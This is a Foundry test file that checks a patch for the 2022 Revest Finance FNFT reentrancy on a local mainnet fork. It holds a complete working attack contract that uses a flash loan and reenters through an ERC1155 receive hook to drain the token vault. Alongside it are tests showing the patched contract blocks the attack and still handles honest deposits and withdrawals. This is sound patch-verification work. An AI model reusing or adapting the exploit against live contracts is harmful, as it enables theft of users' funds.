// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Revest Finance FNFT reentrancy (Mar 2022).
//
// The fix (patch/fix.diff): Revest already inherits OpenZeppelin's ReentrancyGuard
// but never used it. The patch puts `nonReentrant` on every FNFT entry point
// (mintTimeLock, mintValueLock, mintAddressLock, withdrawFNFT, unlockFNFT, splitFNFT,
// extendFNFTMaturity, depositAdditionalToFNFT), as Revest v1.3.1 did. The patched
// runtime in patch/runtime/<address>.hex is the patched source (patch/src/...)
// compiled with the on-chain contract's exact compiler settings, immutables carried
// over; it is built by crypto-training's scripts/build-poc-patch.mjs and is the same
// code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2022-03-Revest_exp --match-path test/Revest_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IUniswapV2PairLike {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

interface IRevestLike {
    struct FNFTConfig {
        address asset;
        address pipeToContract;
        uint256 depositAmount;
        uint256 depositMul;
        uint256 split;
        uint256 depositStopTime;
        bool maturityExtension;
        bool isMulti;
        bool nontransferrable;
    }

    function mintAddressLock(
        address trigger,
        bytes memory arguments,
        address[] memory recipients,
        uint256[] memory quantities,
        FNFTConfig memory fnftConfig
    ) external payable returns (uint256);

    function withdrawFNFT(uint256 fnftId, uint256 quantity) external;

    function depositAdditionalToFNFT(uint256 fnftId, uint256 amount, uint256 quantity) external returns (uint256);
}

interface IFNFTHandlerLike {
    function getNextId() external view returns (uint256);
    function getSupply(uint256 fnftId) external view returns (uint256);
    function balanceOf(address account, uint256 id) external view returns (uint256);
}

IUniswapV2PairLike constant PAIR = IUniswapV2PairLike(0xbC2C5392b0B841832bEC8b9C30747BADdA7b70ca);
IERC20Like constant RENA = IERC20Like(0x56de8BC61346321D4F2211e3aC3c0A7F00dB9b76);
IRevestLike constant REVEST = IRevestLike(0x2320A28f52334d62622cc2EaFa15DE55F9987eD9);
IFNFTHandlerLike constant FNFT_HANDLER = IFNFTHandlerLike(0xe952bda8c06481506e4731C4f54CeD2d4ab81659);
address constant TOKEN_VAULT = 0xA81bd16Aa6F6B25e66965A2f842e9C806c0AA11F;

/// The DeFiHackLabs attack from test/Revest_exp.sol (testExploit + uniswapV2Call +
/// onERC1155Received), moved into its own contract so it can run against both versions.
contract RevestAttacker {
    uint256 public fnftId;
    bool public reentered;

    function run() external {
        PAIR.swap(5 * 1e18, 0, address(this), new bytes(1));
    }

    function uniswapV2Call(address, uint256 amount0, uint256, bytes calldata) public {
        RENA.approve(address(REVEST), type(uint256).max);
        IRevestLike.FNFTConfig memory fnftConfig;
        fnftConfig.asset = address(RENA);
        fnftConfig.pipeToContract = address(0);
        fnftConfig.depositAmount = 0;
        fnftConfig.depositMul = 0;
        fnftConfig.split = 0;
        fnftConfig.depositStopTime = 0;
        fnftConfig.maturityExtension = false;
        fnftConfig.isMulti = true;
        fnftConfig.nontransferrable = false;

        address[] memory recipients = new address[](1);
        uint256[] memory quantities = new uint256[](1);
        recipients[0] = address(this);
        quantities[0] = uint256(2);
        fnftId = REVEST.mintAddressLock(address(this), new bytes(0), recipients, quantities, fnftConfig);
        quantities[0] = uint256(360_000);
        REVEST.mintAddressLock(address(this), new bytes(0), recipients, quantities, fnftConfig);

        REVEST.withdrawFNFT(fnftId + 1, 360_000 + 1);

        RENA.transfer(msg.sender, ((((amount0 / 997) * 1000) / 99) * 100) + 1000);
        RENA.transfer(tx.origin, RENA.balanceOf(address(this)));
    }

    function onERC1155Received(address, address, uint256 id, uint256, bytes calldata) public returns (bytes4) {
        if (id == fnftId + 1 && !reentered) {
            reentered = true;
            REVEST.depositAdditionalToFNFT(fnftId, 1e18, 1);
        }
        return this.onERC1155Received.selector;
    }
}

contract RevestPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x2320a28f52334d62622cc2eafa15de55f9987ed9.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 14_465_356);
        vm.label(address(REVEST), "Revest");
        vm.label(address(FNFT_HANDLER), "FNFTHandler");
        vm.label(TOKEN_VAULT, "TokenVault");
        vm.label(address(RENA), "RENA");
    }

    function _applyPatch() internal {
        vm.etch(address(REVEST), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _deployAttacker() internal returns (RevestAttacker attacker) {
        attacker = new RevestAttacker{salt: bytes32(uint256(0x5e7e57))}();
    }

    /// Control: the unpatched Revest pays out ~352,835 RENA for a 5-RENA flash loan.
    function test_vulnerable_exploitDrainsVault() public {
        RevestAttacker attacker = _deployAttacker();
        uint256 vaultBefore = RENA.balanceOf(TOKEN_VAULT);
        uint256 originBefore = RENA.balanceOf(tx.origin);

        attacker.run();

        uint256 profit = RENA.balanceOf(tx.origin) - originBefore;
        emit log_named_decimal_uint("vulnerable: attacker profit (RENA)", profit, 18);
        emit log_named_decimal_uint("vulnerable: TokenVault RENA before", vaultBefore, 18);
        emit log_named_decimal_uint("vulnerable: TokenVault RENA after", RENA.balanceOf(TOKEN_VAULT), 18);
        assertEq(profit, 352_835_865_880_437_990_126_099, "vulnerable Revest pays out the inflated FNFT");
        assertLt(RENA.balanceOf(TOKEN_VAULT), vaultBefore, "TokenVault is drained");
    }

    /// The patched Revest: the receiver hook's re-entrant depositAdditionalToFNFT hits the
    /// guard, the whole attack reverts, and the TokenVault keeps its RENA.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        RevestAttacker attacker = _deployAttacker();
        uint256 vaultBefore = RENA.balanceOf(TOKEN_VAULT);
        uint256 originBefore = RENA.balanceOf(tx.origin);
        uint256 nextIdBefore = FNFT_HANDLER.getNextId();

        vm.expectRevert(bytes("ReentrancyGuard: reentrant call"));
        attacker.run();

        emit log_named_decimal_uint("patched: TokenVault RENA before", vaultBefore, 18);
        emit log_named_decimal_uint("patched: TokenVault RENA after", RENA.balanceOf(TOKEN_VAULT), 18);
        assertEq(RENA.balanceOf(TOKEN_VAULT), vaultBefore, "TokenVault keeps all its RENA");
        assertEq(RENA.balanceOf(tx.origin), originBefore, "attacker gains nothing");
        assertEq(FNFT_HANDLER.getNextId(), nextIdBefore, "no FNFT was minted");
    }

    /// The patch keeps the honest flow working: mint an address-locked multi FNFT with a
    /// deposit, top it up for all units with depositAdditionalToFNFT, unlock and withdraw.
    /// The patched contract pays out exactly what the original contract pays for the same
    /// honest flow (RENA charges a transfer fee, so the payout is a little under 220 RENA).
    function test_patched_mintDepositWithdrawStillWorks() public {
        uint256 snap = vm.snapshotState();
        uint256 originalPayout = _honestFlow();
        vm.revertToState(snap);

        _applyPatch();
        uint256 patchedPayout = _honestFlow();
        emit log_named_decimal_uint("original: alice withdrew (RENA)", originalPayout, 18);
        emit log_named_decimal_uint("patched:  alice withdrew (RENA)", patchedPayout, 18);
        assertEq(patchedPayout, originalPayout, "same payout as the original contract");
        assertGt(patchedPayout, 2 * 110 ether * 98 / 100, "alice gets back her 2 x (100 + 10) RENA minus RENA's transfer fee");
    }

    function _honestFlow() internal returns (uint256 received) {
        address alice = makeAddr("alice");
        deal(address(RENA), alice, 1_000 ether);

        IRevestLike.FNFTConfig memory cfg;
        cfg.asset = address(RENA);
        cfg.depositAmount = 100 ether;
        cfg.isMulti = true;
        address[] memory recipients = new address[](1);
        uint256[] memory quantities = new uint256[](1);
        recipients[0] = alice;
        quantities[0] = 2;

        vm.startPrank(alice);
        RENA.approve(address(REVEST), type(uint256).max);
        uint256 id = REVEST.mintAddressLock(alice, new bytes(0), recipients, quantities, cfg);
        assertEq(FNFT_HANDLER.balanceOf(alice, id), 2, "alice holds both FNFT units");
        assertEq(FNFT_HANDLER.getSupply(id), 2);

        // Top up every unit by 10 RENA: same series, no new FNFT id.
        uint256 newId = REVEST.depositAdditionalToFNFT(id, 10 ether, 2);
        assertEq(newId, 0, "deposit for the whole supply stays in the same series");

        uint256 aliceBeforeWithdraw = RENA.balanceOf(alice);
        REVEST.withdrawFNFT(id, 2);
        vm.stopPrank();

        received = RENA.balanceOf(alice) - aliceBeforeWithdraw;
        assertEq(FNFT_HANDLER.getSupply(id), 0, "FNFTs burned on withdrawal");
    }
}
